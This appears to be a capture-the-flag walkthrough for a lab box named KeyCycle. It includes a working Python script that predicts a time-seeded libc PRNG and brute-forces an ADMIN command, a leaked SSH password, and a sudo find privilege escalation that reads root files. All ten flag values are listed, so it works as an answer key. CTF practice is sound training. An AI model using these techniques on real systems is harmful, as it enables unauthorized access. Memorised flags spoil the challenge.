# Ironveil Systems -- KeyCycle: live-platform walkthrough

Verified 2026-12-17 against a real instance provisioned through
`ctf-orchestrator`'s own `/instances` API (docker backend), with a
throwaway `team_secret`. No bugs found -- every one of the 10 flags
works end to end over the real network, including a genuine
`srand(time())` prediction attack against the live `ADMIN` command
(no credentials assumed up front).

## Verified chain

```
docker build -t ctf-boxes/ironveil-intermediate-keycycle:latest -f docker/Dockerfile .
docker run -d -e CTF_SECRET=<team_secret> -p 7423:7423 -p 22:22 ctf-boxes/ironveil-intermediate-keycycle:latest
```

**Flags 1, 3, 4** -- plain recon:
```
connect -> banner: Recon flag: HLC{7baac4b638}
STATUS            -> uptime_seconds: N, Flag: HLC{a6a3da7544}
REQUEST <anything>-> Flag: HLC{429d7f77a7}
```

**Flag 5** -- real time-seed prediction. The server seeds libc's PRNG
with `srand(time(NULL))` at startup; its own `STATUS` reply discloses
`uptime_seconds`, so `server_start_time = host_now - uptime_seconds`.
Brute-force a small window around that estimate (guest/host clock
drift + SSH/exec latency mean it's not exact), replaying each
candidate through the *same* libc `rand()` sequence, and submit each
guess live to `ADMIN`:
```python
import socket, ctypes, time
libc = ctypes.CDLL("libc.so.6")
center = int(time.time()) - uptime_seconds
for t in range(center - 20, center + 21):
    libc.srand(ctypes.c_uint(t))
    guess = libc.rand()
    s = socket.create_connection((host, 7423))
    s.recv(4096)
    s.sendall(f"ADMIN {guess}\n".encode())
    resp = s.recv(4096)
    if b"GRANTED" in resp:
        break   # ACCESS GRANTED, leaks svc_keycycle / Cycle-Seed-7!, Flag 5: HLC{22e31f1eb7}
```

**Flag 2** -- `strings` on the stripped binary, via the leaked SSH
credential:
```
ssh svc_keycycle@<host>   # password: Cycle-Seed-7!
strings /opt/keycycled | grep HLC   # -> HLC{c9f1f985c8}
```

**Flags 6, 7** -- plain files in the service account's home:
```
cat user.txt    # HLC{8c8ba27b99}
cat notes.txt   # states Flag 7 directly: HLC{cd35b0333c}
                # also discloses: passwordless sudo on /usr/bin/find
```

**Flags 8, 9, 10** -- GTFOBins `find` privilege escalation to root:
```
sudo find /var/log/keycycle_ops.log -exec cat {} +     # HLC{9cc056f1ec}
sudo find /root/audit_notes.txt /root/root.txt -exec cat {} +
# -> HLC{f5d2ceb28d}, HLC{ba4d1e975b}
```

All 10 values were cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}").hexdigest()[:10]` computed
independently in Python -- exact match for every flag, confirming
these validate correctly against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
